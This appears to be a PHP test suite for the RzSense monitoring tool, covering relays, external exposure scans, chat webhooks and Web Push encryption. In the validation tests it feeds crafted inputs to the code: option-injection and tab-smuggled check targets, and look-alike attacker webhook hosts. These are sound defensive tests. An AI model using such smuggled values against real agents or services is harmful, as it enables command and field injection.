ok($cur !== null && $cur['id'] === $rlId && client_ip() === '192.168.50.21', 'relay: geldige handtekening → het IP van de agent achter de relay telt (ook als RzSense in een submap staat)');
$rlSign('192.168.50.21', time(), 'api.php?action=agent_tests', $rlKey);
ok(Relay::current() === null && client_ip() === '203.0.113.9', 'relay: handtekening voor een ander verzoek → genegeerd, gewoon het adres van de verbinding');
$rlSign('192.168.50.21', time() - 900, 'api.php?action=agent', $rlKey);
ok(Relay::current() === null, 'relay: te oude handtekening (klok of herhaling) → genegeerd');
$rlSign('192.168.50.21', time(), 'api.php?action=agent', bin2hex(random_bytes(32)));
ok(Relay::current() === null, 'relay: onbekende sleutel → genegeerd');
q('UPDATE hosts SET relay_on = 0 WHERE id = ?', [$rlId]);
$rlSign('192.168.50.21', time(), 'api.php?action=agent', $rlKey);
ok(Relay::current() === null, 'relay: server die geen relay is, mag geen IP doorgeven');
q('UPDATE hosts SET relay_on = 1 WHERE id = ?', [$rlId]);
ok(str_contains(Relay::saveNetwork(['name' => 'Kelder', 'cidrs' => '192.168.50.0/24, 10.0.0.0/33'], 'ci'), '10.0.0.0/33')
    && is_string(Relay::saveNetwork(['name' => '', 'cidrs' => '192.168.50.0/24'], 'ci')), 'relay: ongeldige adresreeks of lege naam geweigerd');
$netId = Relay::saveNetwork(['name' => 'Kelder', 'cidrs' => '192.168.50.0/24 fd50::/64', 'relay_id' => $rlId, 'relay_fb_id' => $rlId], 'ci');
ok(is_int($netId) && Relay::networks()[0]['relay_fb_id'] === null, 'relay: netwerk opgeslagen; reserve-relay gelijk aan de relay valt weg');
ok(Relay::agentLines($rlId) === ["0\trelay\t8444\t192.168.50.0/24,fd50::/64"], 'relay: de relay krijgt zijn poort en de netwerken waar hij verkeer uit mag aannemen');
q("INSERT INTO hosts (name, address, mode, enabled, agent_version, agent_key_seen, agent_url, agent_seen) VALUES ('ci-achter', '192.168.50.21', 'agent', 1, '1.108.0', 1, 'https://rz.example.lan', NOW())");
$rbId = (int) db()->lastInsertId();
$pl = array_column(Relay::plan(), null, 'id');
ok($pl[$rbId]['net']['name'] === 'Kelder' && $pl[$rbId]['net']['auto'] && $pl[$rbId]['state'] === 'no_url' && $pl[$rlId]['state'] === 'ok',
    'relay: server valt vanzelf in het netwerk op zijn IP; zolang de relay geen adres heeft, geen overstap');
ok(Relay::saveRelay($rlId, ['url' => 'http://192.168.50.10:8444'], 'ci') !== null && Relay::saveRelay($rlId, ['url' => 'https://192.168.50.10:8444/', 'port' => 8444], 'ci') === null,
    'relay: adres moet https zijn');
$pl = array_column(Relay::plan(), null, 'id');
ok($pl[$rbId]['state'] === 'switch' && $pl[$rbId]['want'] === 'https://192.168.50.10:8444' && $pl[$rbId]['want_fb'] === 'https://rz.example.lan',
    'relay: agent moet overstappen naar de relay, met zijn rechtstreekse adres als reserve');
ok(Relay::apply([], 'ci') === 1, 'relay: overstap klaargezet');
$hb = q('SELECT agent_url_want, agent_url_want_fb, relay_direct_url FROM hosts WHERE id = ?', [$rbId])->fetch();
ok($hb['agent_url_want'] === 'https://192.168.50.10:8444' && $hb['relay_direct_url'] === 'https://rz.example.lan', 'relay: nieuw adres klaar, rechtstreeks adres onthouden');
ok(AgentCrypto::urlSpec('https://192.168.50.10:8444') === "sha256//$rlPin" && Relay::pinForUrl('https://elders.example') === null,
    'relay: adres van de relay wordt vastgezet op het certificaat van de relay');
// Agent stapte over: komt nu via de relay binnen
q("UPDATE hosts SET agent_url = 'https://192.168.50.10:8444', agent_url_want = NULL WHERE id = ?", [$rbId]);
$rlSign('192.168.50.21', time(), 'api.php?action=agent', $rlKey);
Relay::noteVia(['id' => $rbId]);
ok((int) q('SELECT relay_via FROM hosts WHERE id = ?', [$rbId])->fetchColumn() === $rlId && Relay::behind($rlId) === 1 && Relay::downFor($rbId) === null,
    'relay: agent komt via de relay binnen, relay is er');
q('UPDATE hosts SET agent_seen = NOW() - INTERVAL 2 HOUR WHERE id = ?', [$rlId]);
ok((Relay::downFor($rbId)['id'] ?? 0) === $rlId && (Monitor::upstreamDown($rbId)['name'] ?? '') === 'ci-relay', 'relay weg → meldingen van de agent erachter onderdrukt');
$stale = Checks::agentStale(q('SELECT * FROM hosts WHERE id = ?', [$rlId])->fetch());
ok($stale !== null && str_contains($stale['message'], '1 agents'), 'relay weg: de melding van de relay noemt de agents erachter');
// Netwerk zonder relay: terug naar het rechtstreekse adres
Relay::saveNetwork(['id' => $netId, 'name' => 'Kelder', 'cidrs' => '192.168.50.0/24', 'relay_id' => 0], 'ci');
$pl = array_column(Relay::plan(), null, 'id');
ok($pl[$rbId]['state'] === 'switch' && $pl[$rbId]['want'] === 'https://rz.example.lan', 'relay: netwerk zonder relay → terug naar het rechtstreekse adres');
ok(Relay::setNet($rbId, 999999, 'ci') !== null && Relay::setNet($rbId, $netId, 'ci') === null && array_column(Relay::plan(), null, 'id')[$rbId]['net']['auto'] === false,
    'relay: netwerk zelf kiezen');
ok(Relay::deleteNetwork($netId, 'ci') && q('SELECT net_id FROM hosts WHERE id = ?', [$rbId])->fetchColumn() === null, 'relay: netwerk verwijderd, servers weer vanzelf');
// 1.283.0: losse relay-agent (rzmon-agent-relay): bij zijn server, check voor "agent stil", bijwerken via de root-dienst
if (!function_exists('agent_update_instruction')) {
    defined('RZ_API') || define('RZ_API', true);
    require_once SM_ROOT . '/src/api/functies.php';
}
$midSrv = str_repeat('ab', 16);
Relay::noteMid(['id' => $rbId], ['mid' => $midSrv]);
q("INSERT INTO hosts (name, address, mode, enabled, relay_on, agent_seen, agent_version) VALUES ('ci-relay-agent', '', 'agent', 1, 0, NOW(), '1.109.0')");
$raId = (int) db()->lastInsertId();
Relay::fromAgent(q('SELECT * FROM hosts WHERE id = ?', [$raId])->fetch(), ['relay' => ['kind' => 'agent', 'mid' => $midSrv, 'pin' => $rlPin, 'port' => 8445]]);
$ra = q('SELECT relay_on, relay_of, relay_kind, relay_port FROM hosts WHERE id = ?', [$raId])->fetch();
ok((int) $ra['relay_on'] === 1 && (int) $ra['relay_of'] === $rbId && $ra['relay_kind'] === 'agent' && (int) $ra['relay_port'] === 8445,
    'relay-agent: losse agent meldt zich en hoort bij de server met dezelfde machine');
ok((int) q("SELECT COUNT(*) FROM checks WHERE host_id = ? AND type = 'cpu'", [$raId])->fetchColumn() === 1, 'relay-agent: krijgt een check, zodat "agent stil" een melding geeft');
Relay::fromAgent(q('SELECT * FROM hosts WHERE id = ?', [$raId])->fetch(), ['relay' => ['kind' => 'agent', 'mid' => $midSrv, 'pin' => $rlPin, 'port' => 8445]]);
ok((int) q('SELECT COUNT(*) FROM checks WHERE host_id = ?', [$raId])->fetchColumn() === 1, 'relay-agent: geen tweede check');
$ovR = array_column(Relay::overview()['relays'], null, 'id');
ok($ovR[$raId]['kind'] === 'agent' && $ovR[$raId]['of_name'] === 'ci-achter' && $ovR[$raId]['outdated'] === version_compare('1.109.0', AGENT_LATEST, '<'), 'relay-agent: overzicht noemt soort en server');
ok(Relay::agentLines($raId) !== [] && Patch::agentLines($raId) === [], 'relay-agent: wel relayregel, geen updates installeren via de relay');
q('UPDATE hosts SET agent_update_req = NOW(), agent_update_sent = NULL WHERE id = ?', [$raId]);
$GLOBALS['agent_seal'] = ['x', 'y'];
$insR = agent_update_instruction($raId, '1.109.0', ['update' => ['via' => 'relaysd']]);
$insC = (function () use ($raId) { q('UPDATE hosts SET agent_update_req = NOW(), agent_update_sent = NULL WHERE id = ?', [$raId]); return agent_update_instruction($raId, '1.109.0', ['update' => ['via' => 'relay']]); })();
unset($GLOBALS['agent_seal']);
ok(($insR['setup_sha256'] ?? '') === Stealth::relayInstallSha() && $insC === null && str_contains((string) q('SELECT agent_update_status FROM hosts WHERE id = ?', [$raId])->fetchColumn(), 'podman pull'),
    'relay-agent: bijwerken met het relay-installatiescript; in een container niet (nieuwe image)');
q('DELETE FROM hosts WHERE id = ?', [$raId]);
foreach (['HTTP_X_RZ_RELAY', 'HTTP_X_RZ_RELAY_FOR', 'HTTP_X_RZ_RELAY_TS', 'HTTP_X_RZ_RELAY_SIG', 'QUERY_STRING'] as $k) {
    unset($_SERVER[$k]);
}
Relay::reset();
q('DELETE FROM hosts WHERE id IN (?, ?)', [$rbId, $rlId]);

section('Checks via de relay (1.289.0)');
q("INSERT INTO hosts (name, address, mode, enabled, relay_on, agent_version) VALUES ('rc-relay', '10.77.0.2', 'agent', 1, 1, '1.112.0')");
$rcR = (int) db()->lastInsertId();
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('rc-printer', '10.77.0.50', 'remote', 1)");
$rcH = (int) db()->lastInsertId();
$rcNet = Relay::saveNetwork(['name' => 'RC-netwerk', 'cidrs' => '10.77.0.0/24', 'relay_id' => $rcR, 'relay_checks' => 1], 'ci');
q('UPDATE hosts SET net_id = ? WHERE id = ?', [$rcNet, $rcH]);
$rcIds = [];
foreach ([['ping', ''], ['tcp', '9100'], ['http', '/status'], ['dns', 'x']] as [$ty, $tg]) {
    q('INSERT INTO checks (host_id, name, type, target, warn_threshold, crit_threshold) VALUES (?, ?, ?, ?, 100, 500)', [$rcH, "rc $ty", $ty, $tg]);
    $rcIds[$ty] = (int) db()->lastInsertId();
}
$rcLines = array_values(array_filter(Relay::agentLines($rcR), static fn($l) => str_contains($l, "\trchk\t")));
ok($rcLines === ["{$rcIds['ping']}\trchk\tping\t10.77.0.50", "{$rcIds['tcp']}\trchk\ttcp\t10.77.0.50\t9100", "{$rcIds['http']}\trchk\thttp\thttp://10.77.0.50/status\t1"],
    'relay-checks: ping, TCP en HTTP naar de relay (andere soorten niet)');
q("UPDATE hosts SET agent_version = '1.111.0' WHERE id = ?", [$rcR]);
ok(!array_filter(Relay::agentLines($rcR), static fn($l) => str_contains($l, "\trchk\t")), 'relay-checks: een oudere relay-agent krijgt ze niet');
q("UPDATE hosts SET agent_version = '1.112.0' WHERE id = ?", [$rcR]);
ok(!Relay::safeTarget('-f') && !Relay::safeTarget('a b') && Relay::safeTarget('nas.lan') && !Relay::safeUrl('http://x/ a') && !Relay::safeUrl("http://x/\t1") && Relay::safeUrl('https://nas.lan:5001/api?x=1'),
    'relay-checks: geen opties, spaties of tabs in doelen');
$rcHost = q('SELECT * FROM hosts WHERE id = ?', [$rcH])->fetch();
$rcCk = static fn(string $ty) => q('SELECT * FROM checks WHERE id = ?', [$rcIds[$ty]])->fetch();
$rcRun = static fn(string $ty) => Checks::run($rcCk($ty), $rcHost);
ok($rcRun('ping')['status'] === STATUS_UNKNOWN && str_contains($rcRun('ping')['message'], 'rc-relay'), 'relay-checks: nog geen uitkomst = onbekend (met de naam van de relay)');
$rcRelayRow = ['id' => $rcR, 'name' => 'rc-relay'];   // zoals agent_host(): niet alle kolommen
$rcN = Relay::checkResults($rcRelayRow, [
    ['id' => $rcIds['ping'], 't' => 'ping', 'loss' => 0, 'ms' => 4.2],
    ['id' => $rcIds['tcp'], 't' => 'tcp', 'ok' => 0, 'err' => 'geen verbinding'],
    ['id' => $rcIds['http'], 't' => 'http', 'code' => 200, 'ms' => 650],
    ['id' => $rcIds['dns'], 't' => 'ping', 'loss' => 0, 'ms' => 1],      // geen relay-check
    ['id' => $rcIds['http'] + 999, 't' => 'http', 'code' => 200],       // bestaat niet
]);
ok($rcN === 3, 'relay-checks: alleen uitkomsten van checks die de relay moest doen');
$rp = $rcRun('ping');
$rt = $rcRun('tcp');
$rh = $rcRun('http');
ok($rp['status'] === STATUS_OK && (float) $rp['value'] === 4.2 && $rt['status'] === STATUS_CRIT && str_contains($rt['message'], '9100')
    && $rh['status'] === STATUS_CRIT && (float) $rh['value'] === 650.0 && str_contains($rh['message'], 'via relay rc-relay'),
    'relay-checks: zelfde drempels als gewoon (650 ms > critical 500), met "via relay"');
Relay::checkResults($rcRelayRow, [['id' => $rcIds['ping'], 't' => 'ping', 'loss' => 100, 'err' => 'ping ontbreekt'], ['id' => $rcIds['http'], 't' => 'http', 'code' => 503, 'ms' => 20]]);
ok(str_contains($rcRun('ping')['message'], 'ping ontbreekt') && $rcRun('ping')['status'] === STATUS_CRIT && $rcRun('http')['message'] === 'HTTP 503 · via relay rc-relay',
    'relay-checks: reden van een mislukte ping, HTTP-fout');
q("UPDATE agent_data SET updated_at = NOW() - INTERVAL 10 MINUTE WHERE host_id = ? AND metric LIKE 'rchk:%'", [$rcR]);
ok($rcRun('ping')['status'] === STATUS_UNKNOWN, 'relay-checks: oude uitkomst (relay stil) = onbekend');
Relay::saveNetwork(['id' => $rcNet, 'name' => 'RC-netwerk', 'cidrs' => '10.77.0.0/24', 'relay_id' => $rcR, 'relay_checks' => 0], 'ci');
ok(Relay::checkVia($rcCk('ping'), $rcHost) === null && Relay::relayChecks($rcR) === [], 'relay-checks: uit = RzSense doet ze weer zelf');
q('DELETE FROM hosts WHERE id IN (?, ?)', [$rcH, $rcR]);
q('DELETE FROM relay_networks WHERE id = ?', [$rcNet]);

section('Van buitenaf (1.290.0)');
ok(Exposure::addTarget('192.168.1.10', '', 'ci') !== null && Exposure::addTarget('niet geldig', '', 'ci') !== null && Exposure::addTarget('8.8.4.4', 'test', 'ci') === null
    && Exposure::addTarget('Thuis.Voorbeeld.NL', '', 'ci') === null && (int) q("SELECT COUNT(*) FROM exposure_targets WHERE value = 'thuis.voorbeeld.nl'")->fetchColumn() === 1,
    'van buitenaf: alleen openbare adressen en geldige domeinen als doel');
ok(Exposure::portList('') === Exposure::TOP && Exposure::portList('22, 80-82, x, 70000') === [22, 80, 81, 82] && count(Exposure::portList('1-65535')) === 2000,
    'van buitenaf: poorten als lijst en reeksen, hooguit 2000');
$exS = Exposure::parseShodan('{"ports":[443,22,0],"cpes":["cpe:/a:openbsd:openssh:8.2"],"vulns":["CVE-2023-38408","bad"],"tags":["self-signed"],"hostnames":[]}');
ok($exS['ports'] === [443, 22] && $exS['vulns'] === ['CVE-2023-38408'] && $exS['tags'] === ['self-signed'], 'van buitenaf: antwoord van Shodan netjes ingelezen');
$exIps = ['8.8.4.4' => ['thuis.voorbeeld.nl']];
save_setting('exposure_baseline', '');
$exAl = static fn() => (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system' AND title LIKE '%Van buitenaf%'")->fetchColumn();
$exA0 = $exAl();
$exNew = Exposure::store(['shodan' => ['8.8.4.4' => [443, 22]]], $exIps);
(new ReflectionMethod('Exposure', 'alert'))->invoke(null, $exNew, [], $exIps);
ok(count($exNew) === 2 && $exAl() === $exA0 + 1 && setting('exposure_baseline') !== '', 'van buitenaf: de eerste scan is de beginstand (één overzicht)');
Exposure::setExpected('*', 443, true, 'ci');
$exNew = Exposure::store(['shodan' => ['8.8.4.4' => [443, 22]], 'self' => ['8.8.4.4' => [443, 8123, 9999]]], $exIps);
ok(array_column($exNew, 'port') === [8123, 9999], 'van buitenaf: alleen echt nieuwe poorten (ook als een tweede bron ze ziet)');
(new ReflectionMethod('Exposure', 'alert'))->invoke(null, $exNew, [], $exIps);
$exLast = q("SELECT status, message FROM alerts WHERE kind = 'system' ORDER BY id DESC LIMIT 1")->fetch();
ok($exAl() === $exA0 + 2 && (int) $exLast['status'] === STATUS_CRIT && str_contains($exLast['message'], '8123') && str_contains($exLast['message'], 'Home Assistant')
    && str_contains($exLast['message'], '9999'), 'van buitenaf: melding bij nieuwe poorten; Home Assistant open = critical');
$exOv = Exposure::overview();
$exRow = array_column($exOv['rows'], null, 'port');
ok($exRow[443]['expected'] && !$exRow[22]['expected'] && $exRow[22]['risky'] && $exRow[443]['sources'] === ['self', 'shodan'], 'van buitenaf: overzicht met verwacht, risicovol en bronnen');
Exposure::store(['self' => ['8.8.4.4' => [443]]], $exIps);
$exOv = Exposure::overview();
ok(!in_array(8123, array_column($exOv['rows'], 'port'), true) && in_array(22, array_column($exOv['rows'], 'port'), true)
    && in_array(8123, array_map('intval', array_column($exOv['gone'], 'port')), true), 'van buitenaf: weer dicht = weg (per bron), bij "weer dicht"');
$exA2 = $exAl();
(new ReflectionMethod('Exposure', 'alert'))->invoke(null, [], ['8.8.4.4' => ['new_vulns' => ['CVE-2024-6387'], 'first' => false]], $exIps);
ok($exAl() === $exA2 + 1, 'van buitenaf: melding bij nieuwe kwetsbaarheden die Shodan ziet');

section('Van buitenaf: meetpunt (1.300.0)');
save_setting('exposure_auto', '0');
save_setting('exposure_on', '1');
q("DELETE FROM exposure_targets WHERE value <> '8.8.4.4'");
$exPh = (int) q("SELECT id FROM hosts WHERE name = 'ci-a'")->fetchColumn();
$exPo = (int) q("SELECT id FROM hosts WHERE name = 'ci-b'")->fetchColumn();
save_setting('exposure_probe', '0');
ok(Exposure::probeRequest(['8.8.4.4'], [22]) === null && Exposure::agentLines($exPh) === [], 'meetpunt: zonder gekozen server geen vraag');
save_setting('exposure_probe', (string) $exPh);
$exPid = Exposure::probeRequest(['8.8.4.4'], [22, 443, 3389]);
$exPl = Exposure::agentLines($exPh);
ok($exPid !== null && $exPl === ["0\texprobe\t$exPid\t8.8.4.4\t22,443,3389"] && Exposure::agentLines($exPo) === [], 'meetpunt: de vraag gaat alleen naar de gekozen server');
Exposure::fromAgent(['id' => $exPo], ['exprobe' => ['id' => $exPid, 'res' => ['8.8.4.4' => [3389]]]]);
ok(!(int) q("SELECT COUNT(*) FROM exposure WHERE source = 'agent'")->fetchColumn(), 'meetpunt: een antwoord van een andere server telt niet');
Exposure::fromAgent(['id' => $exPh], ['exprobe' => ['id' => $exPid, 'res' => ['8.8.4.4' => [3389, 8080], '1.1.1.1' => [80]]]]);
ok(array_map('intval', q("SELECT port FROM exposure WHERE source = 'agent' AND gone_at IS NULL")->fetchAll(PDO::FETCH_COLUMN)) === [3389] && Exposure::agentLines($exPh) === [],
    'meetpunt: alleen gevraagde adressen en poorten tellen, en de vraag is daarna klaar');
$exOv = Exposure::overview();
ok($exOv['probe'] === $exPh && $exOv['probe_done']['current'] && in_array('agent', array_column($exOv['rows'], null, 'port')[3389]['sources'], true), 'meetpunt: in het overzicht');
save_setting('exposure_probe', '0'); save_setting('exposure_auto', '1'); save_setting('exposure_on', '0');
q('DELETE FROM exposure'); q('DELETE FROM exposure_ok'); q('DELETE FROM exposure_targets');

section('Discord, Slack en Teams (1.284.0)');
ok(Chat::validUrl('discord', 'https://discord.com/api/webhooks/1/abc') && Chat::validUrl('slack', 'https://hooks.slack.com/services/T/B/x')
    && Chat::validUrl('teams', 'https://prod-01.westeurope.logic.azure.com:443/workflows/x/triggers/manual/paths/invoke?sig=y'), 'chat: echte webhook-adressen zijn goed');
ok(!Chat::validUrl('discord', 'http://discord.com/api/webhooks/1/abc') && !Chat::validUrl('discord', 'https://discord.com.evil.nl/api/webhooks/1')
    && !Chat::validUrl('slack', 'https://user:pw@hooks.slack.com/services/x') && !Chat::validUrl('teams', 'https://logic.azure.com/x')
    && !Chat::validUrl('teams', 'https://evil.com/.logic.azure.com/x') && !Chat::validUrl('slack', 'https://hooks.slack.com:8443/services/x')
    && !Chat::validUrl('slack', 'https://discord.com/api/webhooks/1') && !Chat::validUrl('matrix', 'https://hooks.slack.com/x'), 'chat: geen http, vreemde host, inlog, poort of verkeerde dienst');
save_setting('chat_slack_on', '1');
save_setting('chat_slack_url', 'https://evil.example/hook');
ok(!Chat::on('slack') && !Chat::enabled(), 'chat: een ongeldige URL telt als uit');
save_setting('chat_slack_on', '0');
save_setting('chat_slack_url', '');
foreach (['min' => 'warn', 'recovery' => '1', 'info' => '0', 'ids' => '0'] as $k => $v) {
    save_setting("chat_discord_$k", $v);
}
ok(Chat::wants('discord', STATUS_WARN, 'problem') && Chat::wants('discord', STATUS_CRIT, 'problem') && Chat::wants('discord', STATUS_OK, 'recovery')
    && !Chat::wants('discord', STATUS_OK, 'info') && !Chat::wants('discord', STATUS_WARN, 'system') && !Chat::wants('discord', STATUS_CRIT, 'problem', true), 'chat: standaardfilter');
save_setting('chat_discord_min', 'crit');
save_setting('chat_discord_recovery', '0');
save_setting('chat_discord_info', '1');
save_setting('chat_discord_ids', '1');
ok(!Chat::wants('discord', STATUS_WARN, 'problem') && Chat::wants('discord', STATUS_CRIT, 'problem') && !Chat::wants('discord', STATUS_OK, 'recovery')
    && Chat::wants('discord', STATUS_OK, 'info') && Chat::wants('discord', STATUS_CRIT, 'problem', true) && !Chat::wants('discord', STATUS_WARN, 'problem', true), 'chat: alleen critical, info en IDS aan');
$pd = Chat::payload('discord', 'Schijf vol', 'nog 2% @everyone', STATUS_CRIT, 'https://rz.example/ack?x', 'web1');
ok($pd['allowed_mentions'] === ['parse' => []] && $pd['embeds'][0]['color'] === 0xdc2626 && str_contains(json_encode($pd), 'web1'), 'chat: Discord-embed met kleur, server, zonder @everyone');
$ps = Chat::payload('slack', 'Schijf <vol>', 'a & b', STATUS_WARN, '', null);
ok($ps['blocks'][1]['text']['text'] === 'a &amp; b' && count($ps['blocks']) === 3 && $ps['blocks'][0]['type'] === 'header', 'chat: Slack-blocks, tekst ge-escaped, geen knop zonder link');
$pt = Chat::payload('teams', 'Weer OK', 'klaar', STATUS_OK, 'https://rz.example/', 'db1');
ok($pt['attachments'][0]['contentType'] === 'application/vnd.microsoft.card.adaptive' && $pt['attachments'][0]['content']['body'][0]['color'] === 'Good'
    && $pt['attachments'][0]['content']['actions'][0]['url'] === 'https://rz.example/', 'chat: Teams Adaptive Card met knop');
$sn = Chat::send('x', 'y', STATUS_CRIT, 'problem', '');
ok($sn['ok'] === null && $sn['errors'] === [], 'chat: geen kanaal aan = niets verstuurd');
ok(Chat::test('slack', 'https://evil.example/x')['ok'] === false && Chat::test('irc', '')['ok'] === false, 'chat: test weigert vreemde URL en onbekend kanaal');
ok(in_array('chat_teams_url', SECRET_SETTINGS, true), 'chat: webhook-URL is geheim');
ok(array_key_exists('chat', Notify::send('t', 'm', ['channels' => ['pushover' => false, 'email' => false, 'webhook' => false], 'status' => STATUS_WARN, 'event' => 'problem'])), 'chat: Notify geeft chat terug');
foreach (['min' => 'warn', 'recovery' => '1', 'info' => '0', 'ids' => '0'] as $k => $v) {
    save_setting("chat_discord_$k", $v);
}

section('Web Push (1.285.0)');
ok(WebPush::validEndpoint('https://fcm.googleapis.com/fcm/send/abc') && WebPush::validEndpoint('https://web.push.apple.com/QGx')
    && WebPush::validEndpoint('https://updates.push.services.mozilla.com/wpush/v2/x') && WebPush::validEndpoint('https://wns2-db5p.notify.windows.com/w/?token=x'),
    'webpush: adressen van Google, Apple, Mozilla en Microsoft');
ok(!WebPush::validEndpoint('http://fcm.googleapis.com/fcm/send/abc') && !WebPush::validEndpoint('https://push.apple.com.evil.nl/x')
    && !WebPush::validEndpoint('https://127.0.0.1/x') && !WebPush::validEndpoint('https://fcm.googleapis.com:8443/x') && !WebPush::validEndpoint('https://u:p@fcm.googleapis.com/x')
    && !WebPush::validEndpoint('https://evil.example/fcm.googleapis.com'), 'webpush: geen http, eigen server, poort of inlog (het adres komt uit de browser)');
// RFC 8291, bijlage A: precies dezelfde versleutelde tekst
$wb = fn($x) => WebPush::unb64u($x);
// de sleutel van de afzender uit de testvector (openbaar, uit de RFC), rechtstreeks uit het getal d
$asKeyV = openssl_pkey_new(['ec' => ['curve_name' => 'prime256v1', 'd' => $wb('yfWPiYE-n46HLnH0KqZOF1fJJU3MYrct3AELtAQ-oRw')]]);
ok($asKeyV !== false && WebPush::b64u(WebPush::rawPublic($asKeyV)) === 'BP4z9KsN6nGRTbVYI_c7VJSPQTBtkgcy27mlmlMoZIIgDll6e3vCYLocInmYWAmS6TlzAC8wEqKK6PBru3jl7A8', 'webpush: sleutel uit de testvector');
$encV = WebPush::encrypt('When I grow up, I want to be a watermelon', $wb('BCVxsr7N_eNgVRqvHtD0zTZsEc6-VV-JvLexhqUzORcxaOzi6-AYWXvTBHm4bjyPjs7Vd8pZGH6SRpkNtoIAiw4'),
    $wb('BTBZMqHH6r4Tts7J_aSIgg'), $asKeyV, $wb('DGv6ra1nlYgDCS1FRnbzlw'));
ok(WebPush::b64u($encV) === 'DGv6ra1nlYgDCS1FRnbzlwAAEABBBP4z9KsN6nGRTbVYI_c7VJSPQTBtkgcy27mlmlMoZIIgDll6e3vCYLocInmYWAmS6TlzAC8wEqKK6PBru3jl7A_yl95bQpu6cVPTpK4Mqgkf1CXztLVBSt2Ks3oZwbuwXPXLWyouBWLVWGNWQexSgSxsj_Qulcy4a-fN',
    'webpush: versleuteling gelijk aan RFC 8291 (testvector)');
// Zelf ontsleutelen zoals de browser
$uaK = openssl_pkey_new(['private_key_type' => OPENSSL_KEYTYPE_EC, 'curve_name' => 'prime256v1']);
$uaPub = WebPush::rawPublic($uaK);
$uaAuth = random_bytes(16);
$enc = WebPush::encrypt('{"t":"💾 vol"}', $uaPub, $uaAuth);
$asP = substr($enc, 21, 65);
$ikmT = hash_hkdf('sha256', (string) openssl_pkey_derive(WebPush::publicFromRaw($asP), $uaK, 32), 32, "WebPush: info\0" . $uaPub . $asP, $uaAuth);
$ctT = substr($enc, 86);
$ptT = openssl_decrypt(substr($ctT, 0, -16), 'aes-128-gcm', hash_hkdf('sha256', $ikmT, 16, "Content-Encoding: aes128gcm\0", substr($enc, 0, 16)), OPENSSL_RAW_DATA,
    hash_hkdf('sha256', $ikmT, 12, "Content-Encoding: nonce\0", substr($enc, 0, 16)), substr($ctT, -16));
ok($ptT === "{\"t\":\"💾 vol\"}\x02" && substr($enc, 0, 16) !== substr(WebPush::encrypt('x', $uaPub, $uaAuth), 0, 16), 'webpush: het apparaat kan het lezen; elk bericht een nieuwe salt');
// VAPID: JWT met ES256, te controleren met de publieke sleutel
$vh = WebPush::vapidHeader('https://fcm.googleapis.com/fcm/send/abc', 1000);
ok((bool) preg_match('/^vapid t=([\w-]+)\.([\w-]+)\.([\w-]+), k=([\w-]+)$/', $vh, $vm), 'webpush: VAPID-kop met token en sleutel');
$vClaims = json_decode(WebPush::unb64u($vm[2]), true);
$vSig = WebPush::unb64u($vm[3]);
$vInt = fn($x) => (ord(ltrim($x, "\0")[0] ?? "\0") & 0x80 ? "\0" : '') . ltrim($x, "\0");
[$vr, $vs] = [$vInt(substr($vSig, 0, 32)), $vInt(substr($vSig, 32))];
$vDer = "\x30" . chr(4 + strlen($vr) + strlen($vs)) . "\x02" . chr(strlen($vr)) . $vr . "\x02" . chr(strlen($vs)) . $vs;
$vPub = WebPush::publicFromRaw(WebPush::unb64u($vm[4]));
ok($vClaims['aud'] === 'https://fcm.googleapis.com' && $vClaims['exp'] === 1000 + 43200 && !str_contains((string) $vClaims['sub'], '@')
    && $vm[4] === WebPush::publicKey() && $vPub !== null && openssl_verify("$vm[1].$vm[2]", $vDer, $vPub, OPENSSL_ALGO_SHA256) === 1,
    'webpush: handtekening klopt, geen e-mailadres van de gebruiker, publieke sleutel = die van de browser');
ok(in_array('webpush_vapid_private', SECRET_SETTINGS, true) && str_contains((string) setting('webpush_vapid_private', ''), 'PRIVATE KEY'), 'webpush: geheime sleutel bewaard als geheim');
// Apparaten
$wpUid = (int) q("SELECT id FROM users WHERE username = 'admin'")->fetchColumn();
q("INSERT INTO users (username, password_hash, role) VALUES ('wp-ander', 'x', 'user')");
$wpOther = (int) db()->lastInsertId();
$wpSub = ['endpoint' => 'https://fcm.googleapis.com/fcm/send/test1', 'keys' => ['p256dh' => WebPush::b64u($uaPub), 'auth' => WebPush::b64u($uaAuth)]];
ok(WebPush::subscribe($wpUid, ['endpoint' => 'https://evil.example/x'] + $wpSub, 'x') !== null
    && WebPush::subscribe($wpUid, ['endpoint' => $wpSub['endpoint'], 'keys' => ['p256dh' => 'abc', 'auth' => 'abc']], 'x') !== null
    && WebPush::subscribe(0, $wpSub, 'x') !== null, 'webpush: vreemde pushdienst, kapotte sleutels en LAN-login zonder account geweigerd');
ok(WebPush::subscribe($wpUid, $wpSub, "Pixel\x07 8") === null && WebPush::subscribe($wpUid, $wpSub, 'Pixel 8') === null
    && (int) q('SELECT COUNT(*) FROM webpush_subs')->fetchColumn() === 1 && WebPush::enabled(), 'webpush: aanmelden, twee keer = één apparaat');
WebPush::subscribe($wpOther, ['endpoint' => 'https://web.push.apple.com/test2'] + $wpSub, 'iPhone');
$wpMine = WebPush::devices($wpUid, $wpSub['endpoint']);
$wpAll = WebPush::devices(null);
ok(count($wpMine) === 1 && $wpMine[0]['this'] && $wpMine[0]['service'] === 'Google' && $wpMine[0]['name'] === 'Pixel 8' && !isset($wpMine[0]['endpoint'])
    && count($wpAll) === 2 && !str_contains(json_encode($wpAll), 'googleapis'), 'webpush: eigen apparaten, dit apparaat gemarkeerd, adres en sleutels niet naar de browser');
$wpIdOther = (int) q('SELECT id FROM webpush_subs WHERE user_id = ?', [$wpOther])->fetchColumn();
ok(!WebPush::delete($wpIdOther, $wpUid, false) && WebPush::delete($wpIdOther, $wpUid, true), 'webpush: een gebruiker verwijdert alleen zijn eigen apparaat, een beheerder elk');
$wpPl = json_decode(WebPush::payload('Schijf vol', str_repeat('🔥', 2000), 1, ['url' => 'https://rz.example/ack.php?c=1&t=x']), true);
ok(strlen(WebPush::payload('Schijf vol', str_repeat('🔥', 2000), 1, [])) <= 3000 && $wpPl['a'] === 'https://rz.example/ack.php?c=1&t=x' && $wpPl['u'] === $wpPl['a']
    && !$wpPl['q'] && !$wpPl['r'] && json_decode(WebPush::payload('x', 'y', -1, []), true)['q'] && !isset(json_decode(WebPush::payload('x', 'y', 2, []), true)['a']),
    'webpush: klein genoeg, bevestig-knop, stil bij prioriteit -1');
q('DELETE FROM users WHERE id = ?', [$wpOther]);
ok(str_contains(Push::names(), 'Web Push') && Push::enabled(), 'webpush: hoort bij het kanaal Push');
save_setting('webpush_enabled', '0');
ok(!WebPush::enabled() && !str_contains(Push::names(), 'Web Push'), 'webpush: hoofdschakelaar uit');
save_setting('webpush_enabled', '1');
